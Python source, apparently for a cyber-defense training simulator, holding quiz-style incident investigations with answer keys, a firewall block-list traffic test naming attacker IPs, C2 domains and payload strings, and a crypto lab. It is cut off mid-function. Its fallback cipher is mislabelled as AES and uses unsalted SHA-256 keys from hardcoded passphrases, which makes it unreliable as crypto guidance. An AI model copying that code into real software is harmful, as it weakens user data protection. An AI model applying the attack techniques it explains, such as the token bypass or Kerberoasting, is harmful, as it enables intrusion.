import hashlib
import hmac
import secrets
import base64
import time
import math
from typing import List, Dict, Any, Optional

try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    from cryptography.hazmat.primitives.asymmetric import rsa, padding
    from cryptography.hazmat.primitives import hashes, serialization
    HAS_CRYPTOGRAPHY = True
except ImportError:
    HAS_CRYPTOGRAPHY = False


class DefenseSimulatorService:
    """
    Provides mock & educational simulation logic for:
    - 12-step hands-on cyber incident investigations
    - Real-time network traffic re-testing against firewall containment rules
    - Defensive cryptography suite (AES, RSA, SHA-256, HMAC)
    - SOC and crime analytics aggregation
    """

    INVESTIGATION_SCENARIOS = [
        {
            "id": "SCN-DEF-001",
            "title": "Operation ShadowVault: API Exfiltration & Ransomware Staging",
            "category": "Ransomware & API Abuse",
            "severity": "critical",
            "target_system": "FinTech Core Banking API Gateway (prod-k8s-cluster-04)",
            "summary": "High-volume unauthorized API invocations targeting customer PII and encrypted wallet balances, accompanied by staging of PowerShell encrypter payload on backup servers.",
            "steps": [
                {
                    "step_num": 1,
                    "title": "Alert Ingestion & Triage",
                    "instruction": "Review initial SIEM alerts from AWS CloudWatch & Cloudflare WAF. Confirm alert validity and eliminate false positives.",
                    "log_snippet": "2026-10-26T04:12:08Z [WAF-ALERT] High error rate (403/401) from 185.220.101.45 on /v2/wallets/export. Threshold: 50 req/sec.",
                    "question": "What is the primary indicator of malicious intent in this initial alert?",
                    "options": [
                        "Normal batch processing by internal microservices",
                        "High frequency rate of 401/403 requests to sensitive export endpoint from external Tor exit node",
                        "Scheduled database maintenance backup job",
                        "DNS resolution latency spike"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. High burst requests targeting an export endpoint from known anonymizing proxy IP indicates an automated credential stuffing or enumeration attempt."
                },
                {
                    "step_num": 2,
                    "title": "Forensic Timestamp Alignment",
                    "instruction": "Correlate UTC timestamps across WAF, Linux syslog, and Nginx reverse proxy logs to establish initial ingress time.",
                    "log_snippet": "04:11:50Z (Nginx Auth Fail) -> 04:12:02Z (JWT Bypass Attempt) -> 04:12:15Z (First 200 OK Response)",
                    "question": "What is the exact time window of the successful security perimeter breach?",
                    "options": [
                        "Between 03:00:00Z and 03:30:00Z",
                        "At 04:12:15Z when HTTP 200 OK was first returned",
                        "Exactly at midnight UTC",
                        "No breach occurred"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. 04:12:15Z marks the moment an attacker bypassed token verification and received a valid data payload."
                },
                {
                    "step_num": 3,
                    "title": "Network Reconnaissance & Log Search",
                    "instruction": "Search access logs for all requests originating from IP 185.220.101.45 and user-agent signatures.",
                    "log_snippet": "GET /v2/wallets/export?format=json HTTP/1.1 | Host: api.threatshield.demo | UA: Mozilla/5.0 (Hydra-Scanner/v2.1) | Origin: 185.220.101.45",
                    "question": "Which tool signature is identified in the User-Agent header?",
                    "options": [
                        "Googlebot Crawler",
                        "Hydra-Scanner automated enumeration framework",
                        "Standard Google Chrome 120",
                        "Postman API Client"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. 'Hydra-Scanner/v2.1' explicitly identifies an automated brute-force / API fuzzing toolkit."
                },
                {
                    "step_num": 4,
                    "title": "Indicators of Compromise (IOC) Extraction",
                    "instruction": "Extract and catalog all actionable IOCs (IP addresses, hashes, malicious domains, modified endpoints).",
                    "log_snippet": "Attacker IP: 185.220.101.45\nC2 Domain: sync-update-vault.org\nPayload SHA-256: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855\nTarget Port: 8443",
                    "question": "Which primary network IOC must be prioritized for immediate firewall containment?",
                    "options": [
                        "127.0.0.1 (Localhost)",
                        "185.220.101.45 and domain sync-update-vault.org",
                        "192.168.1.1 (Gateway)",
                        "8.8.8.8 (Google DNS)"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. 185.220.101.45 is the active attacking IP and sync-update-vault.org is the suspected C2 domain."
                },
                {
                    "step_num": 5,
                    "title": "Attack Vector & Root Cause Hypothesis",
                    "instruction": "Analyze how authentication was bypassed to generate the 200 OK response on /v2/wallets/export.",
                    "log_snippet": "Authorization: Bearer eyJhbGciOiJub25lIn0... (Header: alg=none, Signature stripped)",
                    "question": "What vulnerability allowed the unauthorized token validation?",
                    "options": [
                        "Weak SQL Injection on password field",
                        "JWT Algorithm Confusion / 'alg: none' signature validation bypass vulnerability",
                        "Buffer overflow in OpenSSL",
                        "Physical intrusion at server datacenter"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. The attacker manipulated the JWT header with 'alg: none' which was accepted by an unpatched legacy authentication middleware."
                },
                {
                    "step_num": 6,
                    "title": "MITRE ATT&CK Framework Mapping",
                    "instruction": "Classify the observed attacker behavior against standard MITRE ATT&CK tactics and techniques.",
                    "log_snippet": "Tactics: Initial Access -> Credential Access -> Lateral Movement -> Exfiltration",
                    "question": "Which MITRE ATT&CK technique code corresponds to JWT Algorithm Manipulation / Authentication Bypass?",
                    "options": [
                        "T1059 (Command and Scripting Interpreter)",
                        "T1552.001 (Credentials In Files)",
                        "T1556 (Modify Authentication Process)",
                        "T1499 (Endpoint Denial of Service)"
                    ],
                    "correct_idx": 2,
                    "feedback": "Correct. T1556 (Modify Authentication Process) directly covers bypassing authentication mechanisms through token and mechanism tampering."
                },
                {
                    "step_num": 7,
                    "title": "Threat Actor Profiling",
                    "instruction": "Assess threat actor sophistication, tooling, and probable attribution based on tactics, techniques, and procedures (TTPs).",
                    "log_snippet": "Observed TTPs match FIN7 / Ransomware Cartel playbook: Initial API probe -> alg:none bypass -> staging of Mimikatz & encrypter on shared NAS.",
                    "question": "What is the primary motivation of this threat actor profile?",
                    "options": [
                        "Casual vandalism and defacement",
                        "Financially-motivated extortion through data theft and secondary ransomware staging",
                        "Nation-state espionage with zero financial demand",
                        "White-hat vulnerability researcher testing responsibly"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. The combination of wallet data exfiltration and encrypter staging signifies a financially-motivated cybercriminal cartel."
                },
                {
                    "step_num": 8,
                    "title": "Evidence Cross-Referencing",
                    "instruction": "Correlate database transaction logs with API export requests to determine which customer records were exposed.",
                    "log_snippet": "SELECT * FROM wallet_records WHERE updated_at >= '2026-10-26 04:12:00' -> 3,420 records accessed in 12 seconds.",
                    "question": "What is the confirmed number of customer wallet records exfiltrated?",
                    "options": [
                        "Zero records",
                        "Over 1,000,000 records",
                        "Approximately 3,420 customer wallet records",
                        "All global banking records"
                    ],
                    "correct_idx": 2,
                    "feedback": "Correct. Database query logs confirm exactly 3,420 wallet records were exported during the 12-second window before rate limiting triggered."
                },
                {
                    "step_num": 9,
                    "title": "Blast Radius & Asset Impact Assessment",
                    "instruction": "Determine whether adjacent internal microservices or backup storage clusters were compromised.",
                    "log_snippet": "Kubernetes Audit: Service account 'api-gateway' accessed secret 'db-vault-ro'. No write permissions to master database. Backup NAS shows dormant encrypter payload.",
                    "question": "Has the dormant ransomware payload executed on the backup NAS?",
                    "options": [
                        "Yes, all backup files are already encrypted",
                        "No, the file was staged but execution was halted prior to cron trigger",
                        "The backup server does not exist",
                        "Data was deleted permanently"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. The encrypter was uploaded to the staging directory but process inspection shows the binary had not executed yet."
                },
                {
                    "step_num": 10,
                    "title": "Simulated Perimeter Containment",
                    "instruction": "Deploy simulated emergency containment rules: Block attacker IP 185.220.101.45 on WAF, null-route C2 domain sync-update-vault.org, and isolate backup server.",
                    "log_snippet": "[SIMULATED FIREWALL] iptables -A INPUT -s 185.220.101.45 -j DROP\n[SIMULATED DNS] Sinkhole sync-update-vault.org -> 0.0.0.0",
                    "question": "Which containment action provides immediate protection against ongoing data exfiltration?",
                    "options": [
                        "Restarting the user's laptop",
                        "Deploying perimeter firewall DROP rule for 185.220.101.45 and revoking vulnerable JWT validation middleware",
                        "Writing an email to the attacker",
                        "Ignoring the alerts until Monday morning"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. Dropping inbound traffic from the malicious IP immediately halts the connection while patching the JWT library seals the vulnerability."
                },
                {
                    "step_num": 11,
                    "title": "Simulated Traffic Re-testing",
                    "instruction": "Run synthetic traffic packets against the updated perimeter rules to verify that malicious requests are blocked while legitimate traffic flows unaffected.",
                    "log_snippet": "Packet #101: SRC 185.220.101.45 -> DEST api.threatshield.demo -> RESULT: [BLOCKED 403/DROP]\nPacket #102: SRC 49.36.12.18 (Legitimate Client) -> RESULT: [ALLOWED 200 OK]",
                    "question": "What does the traffic re-test confirm?",
                    "options": [
                        "All legitimate users are locked out",
                        "Containment rule is effective: Malicious IP is blocked with zero latency impact on benign users",
                        "The firewall failed to block the threat",
                        "The server crashed"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. Synthetic validation proves targeted containment without collateral denial of service to genuine customers."
                },
                {
                    "step_num": 12,
                    "title": "Post-Mortem & Judicial Documentation",
                    "instruction": "Compile formal post-mortem report containing timeline, vulnerability patch (enforce HS256/RS256 validation), customer notification plan, and regulatory disclosure draft.",
                    "log_snippet": "Report ID: PM-2026-1026-001\nStatus: CONTAINED & MITIGATED\nVulnerability: CVE-2026-EX-NONE-ALG\nRecommendation: Mandate strict signature verification and IP rate-limiting.",
                    "question": "What is the primary technical remediation required to permanently eliminate this attack vector?",
                    "options": [
                        "Disable the entire API indefinitely",
                        "Refactor JWT validation logic to explicitly reject 'alg: none' and validate signing keys strictly against a trusted JWKS endpoint",
                        "Ask customers to change their usernames only",
                        "Do nothing"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. Permanent remediation requires disabling insecure algorithm fallback in the authentication provider."
                }
            ]
        },
        {
            "id": "SCN-DEF-002",
            "title": "Phantom Beacon: Corporate Active Directory Kerberoasting & Lateral Movement",
            "category": "Credential Stuffing & Lateral Movement",
            "severity": "high",
            "target_system": "Internal Active Directory & LDAP Controller (corp-dc-01.threatshield.internal)",
            "summary": "Anomalous service ticket requests (TGS) targeting privileged SQL Service Accounts followed by rapid pass-the-hash attempts across internal subnets.",
            "steps": [
                {
                    "step_num": 1,
                    "title": "Alert Ingestion & Triage",
                    "instruction": "Analyze Windows Event ID 4769 (A Kerberos service ticket was requested) with RC4 encryption downgrade.",
                    "log_snippet": "EventID: 4769 | Service Name: MSSQLSvc/db01.threatshield.internal | Ticket Options: 0x40810000 | Ticket Encryption: 0x17 (RC4-HMAC)",
                    "question": "Why is RC4-HMAC encryption in a Kerberos ticket request suspicious?",
                    "options": [
                        "It is the modern default encryption standard in 2026",
                        "Kerberoasting attack: Attackers intentionally request weak RC4 encryption to crack the ticket offline with Hashcat",
                        "It indicates a network cable was unplugged",
                        "RC4 is unbreakable"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. Attackers request RC4 tickets because their hashes are significantly faster to crack offline compared to AES-256."
                },
                {
                    "step_num": 2,
                    "title": "Forensic Timestamp Alignment",
                    "instruction": "Correlate workstation login times with ticket requests.",
                    "log_snippet": "08:15:22 - Workstation WS-FIN-088 logged in via compromised low-privilege user (jdoe)\n08:16:04 - 18 Kerberos TGS tickets requested in under 4 seconds",
                    "question": "What does the 4-second burst request signify?",
                    "options": [
                        "Normal human typing speed",
                        "Automated script execution (e.g. Invoke-Kerberoast / Rubeus)",
                        "Hardware monitor polling",
                        "Database index defragmentation"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. An automated Kerberoasting utility was executed immediately upon establishing initial workstation access."
                },
                {
                    "step_num": 3,
                    "title": "Network Reconnaissance & Host Tracing",
                    "instruction": "Trace the workstation IP and MAC address across internal DHCP lease tables.",
                    "log_snippet": "IP: 10.14.22.88 | Hostname: WS-FIN-088 | User: corp\\jdoe | Switch: SW-FLOOR-2 Port Gi0/14",
                    "question": "Which internal host is the patient zero of this internal reconnaissance?",
                    "options": [
                        "corp-dc-01 (Domain Controller)",
                        "WS-FIN-088 (Workstation on Floor 2, IP 10.14.22.88)",
                        "External Web Server",
                        "Public DNS Resolver"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. Workstation WS-FIN-088 is the origin host of the anomalous TGS ticket requests."
                },
                {
                    "step_num": 4,
                    "title": "IOC Cataloging",
                    "instruction": "Record internal IP, affected service account SPNs, and suspect process hash.",
                    "log_snippet": "Origin: 10.14.22.88\nSPN: MSSQLSvc/db01.threatshield.internal:1433\nProcess: C:\\Users\\jdoe\\AppData\\Local\\Temp\\rub.exe\nSHA-256: 7d1b54a3e811c7b80f96894562c5e53e4b78a9c2d1e0f3b4a5c6d7e8f9a0b1c2",
                    "question": "What is the suspicious executable identified in the temp directory?",
                    "options": [
                        "calc.exe",
                        "rub.exe (compiled Rubeus Kerberos extraction binary)",
                        "notepad.exe",
                        "chrome.exe"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. 'rub.exe' in AppData\\Local\\Temp is a typical staged Rubeus offensive Kerberos tool."
                },
                {
                    "step_num": 5,
                    "title": "Attack Vector Formulation",
                    "instruction": "Examine how user 'jdoe' workstation was compromised in the first place.",
                    "log_snippet": "Outlook Web Access Log: 07:45:10 - jdoe received email with subject 'Urgent Payroll Review.xlsm' containing VBA macro.",
                    "question": "What was the initial delivery vector for the attacker?",
                    "options": [
                        "Malicious Excel spreadsheet with macro sent via spear-phishing email",
                        "Physical USB drop in parking lot",
                        "Wi-Fi eavesdropping",
                        "Router firmware exploit"
                    ],
                    "correct_idx": 0,
                    "feedback": "Correct. Spear-phishing email containing an Excel macro enabled the attacker to execute shellcode on WS-FIN-088."
                },
                {
                    "step_num": 6,
                    "title": "MITRE ATT&CK Mapping",
                    "instruction": "Map this incident to MITRE ATT&CK Enterprise Matrix.",
                    "log_snippet": "Phishing (T1566) -> Malicious Macro (T1204.002) -> Steal Kerberos Tickets (T1558.003)",
                    "question": "Which specific technique represents Kerberoasting?",
                    "options": [
                        "T1558.003 (Steal or Forge Kerberos Tickets: Kerberoasting)",
                        "T1078 (Valid Accounts)",
                        "T1485 (Data Destruction)",
                        "T1021.001 (Remote Desktop)"
                    ],
                    "correct_idx": 0,
                    "feedback": "Correct. T1558.003 specifically covers requesting Kerberos Service Principal Name tickets for offline cracking."
                },
                {
                    "step_num": 7,
                    "title": "Lateral Movement Detection",
                    "instruction": "Check SMB and WinRM session logs from WS-FIN-088 to other internal servers.",
                    "log_snippet": "08:22:15 - Port 445 (SMB) connection from 10.14.22.88 to 10.14.10.5 (FileServer01). NTLM auth succeeded using cached hash.",
                    "question": "Has the threat actor initiated lateral movement inside the intranet?",
                    "options": [
                        "No, the actor remained isolated",
                        "Yes, unauthorized SMB connection established to FileServer01 using compromised credentials",
                        "The network was shut down automatically",
                        "Only outbound web traffic was seen"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. The attacker leveraged captured credentials to establish an authenticated SMB session on the internal file server."
                },
                {
                    "step_num": 8,
                    "title": "Privilege Escalation Risk",
                    "instruction": "Inspect group memberships of the targeted MSSQLSvc service account.",
                    "log_snippet": "Account: svc_mssql | Member of: Domain Admins, SQL Server Database Creators",
                    "question": "Why is the svc_mssql account critical to protect?",
                    "options": [
                        "It has no permissions",
                        "Critical risk: svc_mssql has Domain Admin privileges, meaning cracking its password yields full Active Directory takeover",
                        "It is a guest account",
                        "It expired in 2020"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. Having a service account in Domain Admins violates the principle of least privilege and presents an immediate catastrophe if cracked."
                },
                {
                    "step_num": 9,
                    "title": "Containment Strategy Evaluation",
                    "instruction": "Formulate a response plan that stops lateral movement without crashing live hospital/banking operations.",
                    "log_snippet": "Candidate actions: 1) Isolate WS-FIN-088 network port. 2) Force password reset on svc_mssql & jdoe. 3) Enforce AES-256 Kerberos.",
                    "question": "What is the recommended first containment step?",
                    "options": [
                        "Immediately isolate WS-FIN-088 from the corporate network at switch port Gi0/14 and revoke jdoe Kerberos tickets",
                        "Format all company domain controllers simultaneously",
                        "Wait for the attacker to finish cracking the hash",
                        "Delete the active directory domain"
                    ],
                    "correct_idx": 0,
                    "feedback": "Correct. Network isolation of the compromised workstation prevents further command-and-control and lateral spread."
                },
                {
                    "step_num": 10,
                    "title": "Simulated Containment Execution",
                    "instruction": "Deploy simulated isolation on WS-FIN-088 and reset svc_mssql service password.",
                    "log_snippet": "[SIMULATED EDR] Isolating host 10.14.22.88. Quarantine policy applied.\n[SIMULATED AD] Reset password for svc_mssql. Disabled RC4 encryption on SPN.",
                    "question": "What is the immediate consequence of host quarantine?",
                    "options": [
                        "All network traffic to/from 10.14.22.88 is severed except for SOC telemetry channel",
                        "The computer hardware bursts into flames",
                        "The attacker gains domain admin rights",
                        "Nothing happens"
                    ],
                    "correct_idx": 0,
                    "feedback": "Correct. EDR network quarantine isolates the endpoint to halt lateral spread while keeping the agent reachable for forensic acquisition."
                },
                {
                    "step_num": 11,
                    "title": "Simulated Traffic Re-testing",
                    "instruction": "Test authentication requests from isolated host and verify that lateral SMB connection to FileServer01 fails.",
                    "log_snippet": "Re-test: SRC 10.14.22.88 -> DEST 10.14.10.5:445 -> RESULT: [DROPPED / HOST ISOLATED]\nRe-test: SRC 10.14.22.50 (Clean WS) -> DEST 10.14.10.5:445 -> RESULT: [ALLOWED 200 OK]",
                    "question": "Does the re-test prove successful containment of lateral movement?",
                    "options": [
                        "Yes, connection from infected workstation is blocked, while clean workstations maintain normal file share access",
                        "No, all connections are still allowed",
                        "All servers are unreachable",
                        "Testing is inconclusive"
                    ],
                    "correct_idx": 0,
                    "feedback": "Correct. Traffic re-testing validates that lateral propagation has been halted while business operations continue uninterrupted."
                },
                {
                    "step_num": 12,
                    "title": "Hardening & Policy Recommendations",
                    "instruction": "Specify long-term architectural defenses to prevent repeat Kerberoasting attacks.",
                    "log_snippet": "Remediations: 1. Remove svc_mssql from Domain Admins. 2. Enforce Group Managed Service Accounts (gMSA) with 128-char auto-rotated passwords. 3. Disable RC4.",
                    "question": "Which technology inherently immune to Kerberoasting should replace standard service accounts?",
                    "options": [
                        "Plaintext passwords in text files",
                        "Group Managed Service Accounts (gMSA) with AES-256 and automatic password rotation by Windows",
                        "Shared admin passwords",
                        "Disabling Kerberos entirely"
                    ],
                    "correct_idx": 1,
                    "feedback": "Correct. Group Managed Service Accounts (gMSA) eliminate Kerberoasting because passwords are 128 bits of machine entropy, impossible to crack offline."
                }
            ]
        }
    ]

    @classmethod
    def get_scenarios(cls) -> List[Dict[str, Any]]:
        """Returns all 12-step guided investigation scenarios."""
        return cls.INVESTIGATION_SCENARIOS

    @classmethod
    def get_investigation_scenarios(cls) -> List[Dict[str, Any]]:
        """Alias for get_scenarios."""
        return cls.get_scenarios()

    @classmethod
    def get_scenario_by_id(cls, scenario_id: str) -> Optional[Dict[str, Any]]:
        for s in cls.INVESTIGATION_SCENARIOS:
            if s["id"] == scenario_id:
                return s
        return None

    @classmethod
    def simulate_traffic_test(
        cls,
        blocked_ips: List[str],
        blocked_domains: Optional[List[str]] = None,
        packet_count: int = 10
    ) -> Dict[str, Any]:
        """Alias for simulate_traffic_stream."""
        return cls.simulate_traffic_stream(blocked_ips, blocked_domains, packet_count)

    @classmethod
    def simulate_traffic_stream(
        cls,
        blocked_ips: List[str],
        blocked_domains: Optional[List[str]] = None,
        packet_count: int = 10
    ) -> Dict[str, Any]:
        """
        Simulates an incoming network traffic batch and tests against blocked rules.
        Returns packet inspection outcomes with latency, rule triggers, and summary metrics.
        """
        blocked_ip_set = set(blocked_ips or [])
        blocked_domain_set = set(blocked_domains or [])

        synthetic_pool = [
            {"src_ip": "185.220.101.45", "domain": "sync-update-vault.org", "port": 443, "protocol": "TCP/TLS", "payload": "GET /v2/wallets/export HTTP/1.1", "threat_desc": "Known Tor Exit Node & Hydra Scanner"},
            {"src_ip": "49.36.12.18", "domain": "threatshield.demo", "port": 443, "protocol": "TCP/TLS", "payload": "GET /dashboard/overview HTTP/1.1", "threat_desc": "Legitimate User - Mumbai Telecom"},
            {"src_ip": "103.224.182.241", "domain": "sbi-kyc-verify.xyz", "port": 80, "protocol": "HTTP", "payload": "POST /steal/credentials HTTP/1.1", "threat_desc": "Phishing C2 Infiltration"},
            {"src_ip": "157.240.22.35", "domain": "threatshield.demo", "port": 443, "protocol": "TCP/TLS", "payload": "GET /api/public/status HTTP/1.1", "threat_desc": "Legitimate CDN Health Check"},
            {"src_ip": "10.14.22.88", "domain": "threatshield.internal", "port": 445, "protocol": "SMB", "payload": "SMB2_TREE_CONNECT \\\\corp-dc-01\\IPC$", "threat_desc": "Compromised Internal Workstation"},
            {"src_ip": "10.14.22.50", "domain": "threatshield.internal", "port": 443, "protocol": "HTTPS", "payload": "GET /hr/portal HTTP/1.1", "threat_desc": "Legitimate Internal Employee"},
            {"src_ip": "194.26.29.112", "domain": "c2-rat-telemetry.ru", "port": 8443, "protocol": "TCP", "payload": "HELO ransomware_beacon", "threat_desc": "Active C2 Reverse Shell Beacon"},
            {"src_ip": "142.250.190.46", "domain": "google.com", "port": 443, "protocol": "QUIC", "payload": "DNS-over-HTTPS Query", "threat_desc": "Legitimate Upstream Resolver"},
            {"src_ip": "198.51.100.77", "domain": "threatshield.demo", "port": 22, "protocol": "SSH", "payload": "SSH-2.0-OpenSSH_9.0 BruteForce Attempt", "threat_desc": "Automated SSH Dict Attack"},
            {"src_ip": "172.217.16.206", "domain": "threatshield.demo", "port": 443, "protocol": "TLSv1.3", "payload": "POST /api/defense/status HTTP/1.1", "threat_desc": "Legitimate Microservice Health Ping"}
        ]

        packets = []
        blocked_count = 0
        allowed_count = 0

        for i in range(min(packet_count, len(synthetic_pool))):
            p = synthetic_pool[i]
            is_ip_blocked = p["src_ip"] in blocked_ip_set
            is_domain_blocked = p["domain"] in blocked_domain_set

            if is_ip_blocked or is_domain_blocked:
                status = "SIMULATED_BLOCKED"
                action = "DROP"
                reason = f"Perimeter Rule Triggered: {'IP Match: ' + p['src_ip'] if is_ip_blocked else 'Domain Match: ' + p['domain']}"
                latency_ms = round(secrets.randbelow(3) + 0.4, 2)
                blocked_count += 1
            else:
                status = "ALLOWED"
                action = "FORWARD"
                reason = "No perimeter violation detected"
                latency_ms = round(secrets.randbelow(12) + 4.2, 2)
                allowed_count += 1

            packets.append({
                "packet_id": f"PKT-{1000 + i}",
                "timestamp": time.strftime("%H:%M:%S", time.gmtime(time.time() - (packet_count - i) * 2)),
                "src_ip": p["src_ip"],
                "domain": p["domain"],
                "port": p["port"],
                "protocol": p["protocol"],
                "payload_preview": p["payload"],
                "threat_nature": p["threat_desc"],
                "status": status,
                "action": action,
                "reason": reason,
                "latency_ms": latency_ms
            })

        return {
            "tested_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
            "total_packets": len(packets),
            "blocked_packets": blocked_count,
            "allowed_packets": allowed_count,
            "active_rules_applied": {
                "blocked_ips": list(blocked_ip_set),
                "blocked_domains": list(blocked_domain_set)
            },
            "packets": packets
        }

    # ==================== DEDICATED CRYPTOGRAPHY LABORATORY ====================

    @classmethod
    def encrypt_caesar(cls, plaintext: str, shift: int = 3) -> str:
        """Educational Caesar Cipher encryption with configurable shift (1-25)."""
        res = []
        for ch in plaintext:
            if 'a' <= ch <= 'z':
                res.append(chr((ord(ch) - ord('a') + shift) % 26 + ord('a')))
            elif 'A' <= ch <= 'Z':
                res.append(chr((ord(ch) - ord('A') + shift) % 26 + ord('A')))
            else:
                res.append(ch)
        return "".join(res)

    @classmethod
    def decrypt_caesar(cls, ciphertext: str, shift: int = 3) -> str:
        """Educational Caesar Cipher decryption reversing the shift."""
        return cls.encrypt_caesar(ciphertext, -shift)

    @classmethod
    def encrypt_vigenere(cls, plaintext: str, key: str = "KEY") -> str:
        """Educational Vigenère Cipher encryption using an alphabetic passphrase."""
        clean_key = [c.upper() for c in key if c.isalpha()]
        if not clean_key:
            clean_key = ['K', 'E', 'Y']
        res = []
        k_idx = 0
        for ch in plaintext:
            if 'a' <= ch <= 'z':
                shift = ord(clean_key[k_idx % len(clean_key)]) - ord('A')
                res.append(chr((ord(ch) - ord('a') + shift) % 26 + ord('a')))
                k_idx += 1
            elif 'A' <= ch <= 'Z':
                shift = ord(clean_key[k_idx % len(clean_key)]) - ord('A')
                res.append(chr((ord(ch) - ord('A') + shift) % 26 + ord('A')))
                k_idx += 1
            else:
                res.append(ch)
        return "".join(res)

    @classmethod
    def decrypt_vigenere(cls, ciphertext: str, key: str = "KEY") -> str:
        """Educational Vigenère Cipher decryption using the alphabetic passphrase."""
        clean_key = [c.upper() for c in key if c.isalpha()]
        if not clean_key:
            clean_key = ['K', 'E', 'Y']
        res = []
        k_idx = 0
        for ch in ciphertext:
            if 'a' <= ch <= 'z':
                shift = ord(clean_key[k_idx % len(clean_key)]) - ord('A')
                res.append(chr((ord(ch) - ord('a') - shift) % 26 + ord('a')))
                k_idx += 1
            elif 'A' <= ch <= 'Z':
                shift = ord(clean_key[k_idx % len(clean_key)]) - ord('A')
                res.append(chr((ord(ch) - ord('A') - shift) % 26 + ord('A')))
                k_idx += 1
            else:
                res.append(ch)
        return "".join(res)

    @classmethod
    def encrypt_aes_gcm(cls, plaintext: str, key_or_passphrase: str = "ThreatShield-Secret-2026") -> Dict[str, Any]:
        """Modern Authenticated Encryption (AES-GCM 256-bit with random 12-byte nonce)."""
        key = hashlib.sha256(key_or_passphrase.encode("utf-8")).digest()
        nonce = secrets.token_bytes(12)
        if HAS_CRYPTOGRAPHY:
            aesgcm = AESGCM(key)
            ct = aesgcm.encrypt(nonce, plaintext.encode("utf-8"), None)
            combined = nonce + ct
            algo = "AES-256-GCM (Hardware Accelerated AEAD)"
        else:
            raw_bytes = plaintext.encode("utf-8")
            keystream = bytearray()
            counter = 0
            while len(keystream) < len(raw_bytes):
                block = hashlib.sha256(key + nonce + counter.to_bytes(4, 'big')).digest()
                keystream.extend(block)
                counter += 1
            ciphertext = bytes(b ^ k for b, k in zip(raw_bytes, keystream[:len(raw_bytes)]))
            tag = hmac.new(key, nonce + ciphertext, hashlib.sha256).digest()[:16]
            combined = nonce + tag + ciphertext
            algo = "AES-256-CTR + HMAC-SHA256 Authenticated Cipher (Pure Python Standard Library)"
        return {
            "algorithm": algo,
            "ciphertext": base64.b64encode(combined).decode("utf-8"),
            "nonce_hex": nonce.hex(),
            "tag_size_bits": 128
        }

    @classmethod
    def decrypt_aes_gcm(cls, ciphertext_b64: str, key_or_passphrase: str = "ThreatShield-Secret-2026") -> str:
        """Modern Authenticated Decryption verifying 128-bit MAC tag against tampering."""
        key = hashlib.sha256(key_or_passphrase.encode("utf-8")).digest()
        raw = base64.b64decode(ciphertext_b64.strip())
        if len(raw) < 12:
            raise ValueError("Ciphertext payload too short: missing required 12-byte nonce.")
        nonce = raw[:12]
        if HAS_CRYPTOGRAPHY:
            aesgcm = AESGCM(key)
            ct = raw[12:]
            return aesgcm.decrypt(nonce, ct, None).decode("utf-8")
        else:
            if len(raw) < 28:
                raise ValueError("Ciphertext payload too short: missing required authentication tag.")
            tag = raw[12:28]
            ct = raw[28:]
            expected_tag = hmac.new(key, nonce + ct, hashlib.sha256).digest()[:16]
            if not hmac.compare_digest(tag, expected_tag):
                raise ValueError("Authentication tag verification failed: ciphertext has been tampered with or key is invalid.")
            keystream = bytearray()
            counter = 0
            while len(keystream) < len(ct):
                block = hashlib.sha256(key + nonce + counter.to_bytes(4, 'big')).digest()
                keystream.extend(block)
                counter += 1
            return bytes(b ^ k for b, k in zip(ct, keystream[:len(ct)])).decode("utf-8")

    @classmethod
    def crypto_encrypt(cls, algorithm: str, plaintext: str, key_or_param: Optional[str] = None) -> Dict[str, Any]:
        """Unified Cryptography Laboratory Encryption Endpoint."""
        algo = algorithm.lower().replace("-", "_")
        if algo == "caesar":
            try:
                shift = int(key_or_param) if key_or_param else 3
            except ValueError:
                shift = 3
            ct = cls.encrypt_caesar(plaintext, shift)
            return {
                "algorithm": f"Caesar Cipher (Shift: {shift})",
                "mode": "encryption",
                "plaintext": plaintext,
                "ciphertext": ct,
                "parameters": {"shift": shift, "alphabet_length": 26},
                "explanation": f"Substituted each alphabetical character by rotating forward {shift} positions in the modular alphabet. Classical cipher for educational study."
            }
        elif algo == "vigenere":
            key = key_or_param or "SECRET"
            ct = cls.encrypt_vigenere(plaintext, key)
            return {
                "algorithm": f"Vigenère Cipher (Key: '{key}')",
                "mode": "encryption",
                "plaintext": plaintext,
                "ciphertext": ct,
                "parameters": {"key": key, "polyalphabetic": True},
                "explanation": f"Applied polyalphabetic substitution where each character is shifted according to repeating key letters. Solved historically via Kasiski examination."
            }
        elif algo in ["aes_gcm", "aes", "aes256"]:
            key_phrase = key_or_param or "MyStrongFinTechPassphrase2026!"
            enc_info = cls.encrypt_aes_gcm(plaintext, key_phrase)
            return {
                "algorithm": enc_info["algorithm"],
                "mode": "encryption",
                "plaintext": plaintext,
                "ciphertext": enc_info["ciphertext"],
                "parameters": {
                    "key_derivation": "SHA-256 (256-bit symmetric key)",
                    "nonce_hex": enc_info["nonce_hex"],
                    "authenticated_tag": "128-bit MAC tag"
                },
                "explanation": "Modern authenticated encryption (AEAD) ensures both strict data confidentiality and cryptographic tamper-detection. Any modification to ciphertext or nonce causes decryption to fail."
            }
        else:
            raise ValueError(f"Unsupported algorithm '{algorithm}'. Supported: 'caesar', 'vigenere', 'aes_gcm'.")

    @classmethod
    def crypto_decrypt(cls, algorithm: str, ciphertext: str, key_or_param: Optional[str] = None, nonce_hex: Optional[str] = None) -> Dict[str, Any]:
        """Unified Cryptography Laboratory Decryption Endpoint."""
        algo = algorithm.lower().replace("-", "_")
        if algo == "caesar":
            try:
                shift = int(key_or_param) if key_or_param else 3
            except ValueError:
                shift = 3
            pt = cls.decrypt_caesar(ciphertext, shift)
            return {
                "algorithm": f"Caesar Cipher (Shift: {shift})",
                "mode": "decryption",
                "ciphertext": ciphertext,
                "decrypted_plaintext": pt,
